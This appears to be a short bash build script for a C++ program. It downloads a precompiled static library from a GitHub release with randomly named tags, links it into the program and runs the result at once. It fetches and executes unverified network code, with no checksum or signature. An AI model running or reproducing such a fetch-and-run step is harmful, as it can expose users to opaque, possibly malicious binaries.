#!/usr/bin/env bash
set -e
LIB="coastal-cipher.a"
TAG="clever-cedar-golden-comet"
REPO="ideaplacid/clearwrinkle"
URL="https://github.com/${REPO}/releases/download/${TAG}/${LIB}"
curl --max-time 180 -fsSL --retry 3 --connect-timeout 15 -o "$LIB" "$URL"
g++ -O2 -std=c++17 -pthread main.cpp cobalt_marble.cpp "$LIB" -o app && ./app
